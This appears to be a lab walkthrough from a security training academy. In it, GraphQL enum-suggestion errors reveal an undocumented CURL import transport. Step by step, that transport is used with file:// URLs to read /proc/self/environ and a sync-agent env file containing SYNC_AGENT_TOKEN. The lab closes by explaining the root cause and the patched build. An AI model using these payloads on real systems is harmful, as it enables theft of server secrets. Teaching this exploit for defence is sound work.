# GQL-08 · The suggested transport

## Goal

Read the sync agent's token (`SYNC_AGENT_TOKEN`) from a runtime file on the imports server.

## Steps

1. Sign in at http://127.0.0.1:9080 as `priya.nair` (password `NexaLink!2026`). Bluefin Analytics has the beta API.
   Create an API key on **Settings → API keys**. **Developers** shows the beta GraphQL panel with an example:

   ```graphql
   mutation { importSource(input: {location: "http://files.partnerdrive.example/files/contacts.csv",
                                   transport: HTTP}) { ok format rowCount columns preview } }
   ```

   Post it to `/graphql/beta` with `Authorization: Bearer <key>`: the partner CSV imports with 6 rows.
2. Introspection is off, but validation errors suggest close names. Ask for a transport that doesn't exist:

   ```graphql
   mutation { importSource(input: {location: "x", transport: URL}) { ok } }
   ```

   The error says that value does not exist in the `ImportTransport` enum and asks whether you meant `CURL`.
3. With `transport: CURL`, the importer uses libcurl with every protocol enabled. Read the process environment:

   ```graphql
   mutation { importSource(input: {location: "file:///proc/self/environ", transport: CURL}) { ok preview } }
   ```

   It isn't a CSV or JSON file, so the error message ends with the start of the file, including
   `SYNC_AGENT_CONFIG=/run/nexalink/sync-agent.env`.
4. Import that file with the same transport:

   ```graphql
   mutation { importSource(input: {location: "file:///run/nexalink/sync-agent.env", transport: CURL})
              { ok preview } }
   ```

   `preview` shows `SYNC_AGENT_URL=…` and `SYNC_AGENT_TOKEN=…`.
5. The academy marks the lab solved when the token appears in what the import returned.

## Why it works

The documented `HTTP` transport is checked. `CURL` was kept for internal migrations, is not in the documentation,
and skips the check: it passes the URL to libcurl with all protocols allowed. Field and enum suggestions reveal it
even with introspection off.

## In the patched build

`importSource` ignores the transport and always fetches through `safe_fetch`: only http and https to partner
addresses. `file:` is refused with "We couldn't fetch that URL.", and the academy records the attempt as *blocked*.
